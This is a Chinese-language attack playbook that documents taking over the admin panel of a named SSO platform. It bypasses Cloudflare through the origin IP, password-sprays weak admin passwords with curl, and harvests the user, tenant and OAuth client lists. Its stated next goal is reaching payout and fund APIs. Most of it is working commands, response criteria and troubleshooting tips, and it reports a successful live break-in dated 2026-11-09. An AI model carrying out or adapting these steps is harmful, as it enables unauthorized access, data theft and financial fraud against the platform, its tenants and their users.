# Yescure/Horabot 平台 SSO 管理员弱口令 → session 会话接管管理面

## 0. 适用面与指纹
- 平台型 SSO（登录门户 title `Dashboard - Yescure SSO`），主域前置 Cloudflare。
- 登录接口是 `POST /login`，`Content-Type: application/json`，体 `{"username":..,"password":..}`。
- 成功下发 `set-cookie: session=<uuid>; HttpOnly; SameSite=Lax; Secure; Domain=.<主域>; Max-Age=86400`。
- 配套管理 API：`/me`、`/admin/overview`、`/admin/users`、`/admin/vendors`、`/admin/oauth-clients`。
- 失败响应无提示、无差异：HTTP 401 + 空 body；成功 200 + Cookie。仅凭状态码即可判定。
- 无验证码、无失败锁定、无 IP 封禁（源站直连面；走 CF 可能触发 5 秒盾）。

## 1. 前置
1. 源站 IP（本例经被动 DNS 命中平台工具子域的 A 记录；探测手法见同族条目
   「源站 IP 暴露：IP+Host 绕过 Cloudflare」）。
2. 本机系统代理会按 Host/SNI 分流把请求送回 CF 边缘 —— 全程 `--noproxy '*'`，
   或改在无代理出口复核。
3. 低频喷洒：间隔 ≥1s，先小字典（≤60 次）。

## 2. 登录
```bash
curl -sk --noproxy '*' -i -X POST 'https://<ORIGIN_IP>/login' \
  -H 'Host: api.<主域>' \
  -H 'Content-Type: application/json' \
  --data '{"username":"admin","password":"Admin123"}'
```
实测（2026-11-09，源站直连）：
```
HTTP/2 200
set-cookie: session=<REDACTED>; HttpOnly; SameSite=Lax; Secure; Domain=.yescureapp.com; Max-Age=86400
```
其余候选口令（同轮 51 次）一律 `HTTP/2 401` + 空 body，说明不是通配放行。

## 3. 判定是管理员而不是普通用户
```bash
curl -sk --noproxy '*' 'https://<ORIGIN_IP>/me' \
  -H 'Host: api.<主域>' -H 'Cookie: session=<SESSION>'
```
```
{"email":"admin@<主域>","role":"admin","user_id":"<uuid>","username":"admin"}
```
`role=admin` 才算接管管理面；`role=user`/`vendor` 只是普通租户，别当成功。

## 4. 管理面取数（证明影响面）
```bash
C='Cookie: session=<SESSION>'; H='Host: api.<主域>'
curl -sk --noproxy '*' 'https://<ORIGIN_IP>/admin/overview' -H "$H" -H "$C"
# {"total_vendors":11,"total_users":49}

curl -sk --noproxy '*' 'https://<ORIGIN_IP>/admin/users?limit=500&offset=0'   -H "$H" -H "$C"
curl -sk --noproxy '*' 'https://<ORIGIN_IP>/admin/vendors?limit=500&offset=0' -H "$H" -H "$C"
curl -sk --noproxy '*' 'https://<ORIGIN_IP>/admin/oauth-clients'             -H "$H" -H "$C"
```
- `/admin/vendors` 返回租户列表（tenant_id、name、plan、status）——本例 11 个租户、含 enterprise 计划。
- `/admin/oauth-clients` 返回全部 OAuth 客户端的 client_id 与配置（约 5.9KB），
  是后续横向（伪造回调、接管第三方登录）的关键材料。
- 以上均 200 + 真实业务数据即成立；返回空 items/占位数据视为该端点未开放。

## 5. 边界：这个 admin 会话**不一定**能碰资金面
用同一 Cookie 去打同源的其他 vhost，做带/不带 Cookie 的对照：
```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://<ORIGIN_IP>/api/fetchInfo' -H 'Host: apiv2.<平台域>' -H "$C"
```
- 无 Cookie：`302 Location: https://auth.<主域>/login?...error=Admin+session+is+required`
- 带 admin Cookie：302 消失（本例变 `404 text/html` Astro 404 页）

结论：admin 网关校验**已通过**（302 不再出现），但该 vhost 只托管管理静态前端，
资金/出款 API 不在这个源站。**不要把 302 消失当成拿到资金面**，必须继续找真正的
业务 API 主机（玩家端/支付回调/商户 API 子域），或用 `/admin/oauth-clients` 里的
client 凭据去换业务侧 token。

## 6. 判据汇总
| 现象 | 结论 |
|---|---|
| POST /login → 200 + `session=` Cookie | 口令命中，会话签发 |
| POST /login → 401 + 空 body | 口令错（无差异提示，只能逐个试） |
| /me → `role=admin` | 平台管理员会话，接管成立 |
| /me → `role=user/vendor` | 仅普通租户账号，不算接管 |
| /admin/overview 200 + 真实计数 | 管理面可读，影响面确认 |
| 同源其他 vhost：带 Cookie 302 消失 | 网关鉴权通过（不等于有资金 API） |
| 带 Cookie 仍 302 | 该 vhost 用另一套鉴权/另一套 Cookie 域，会话不通用 |

## 7. 失败时的常见原因
1. **打到了 CF 边缘**：响应带 `cf-ray` / `server: cloudflare`，口令喷洒会吃 5 秒盾或
   被 403；必须 `--noproxy '*'` 且 URL 用 IP + Host 头。
2. **Host 头不对**：只拿 200 通用页 / 404，说明该 vhost 不存在或不是 api 子域；
   把被动 DNS 里的兄弟子域（auth./api./apiv2./app.）逐个当 Host 试，用
   status + Content-Length 差分定位。
3. **Cookie 域不匹配**：Cookie 是 `Domain=.<主域>`，若改打 IP 直连的另一域名，
   部分客户端会拒发；显式 `-H 'Cookie: ...'` 最稳。
4. **只拿到 401 就放弃**：目标无锁定，但仍有速率限制的可能；保持 ≥1s 间隔、
   口令表放土口令（Admin123 / admin123 / 123456 / Admin@123 / admin888）。
5. **把登录成功当出金成功**：SSO 管理面 ≠ 资金面。必须继续定位业务 API，
   并对资金写操作拿到落地证据才算打通。

## 8. 本条目未完成的部分（如实记录）
- 已拿下 SSO 平台管理面（11 租户 / 49 用户 / OAuth 客户端全量配置）。
- **未**在 apiv2 源站找到资金/出款 API（该 vhost 仅静态前端，admin Cookie 只换来 404）。
- 代付/提现的发起接口、通道选择、限额、风控阈值、回调对账：未还原，未下发，未到账。
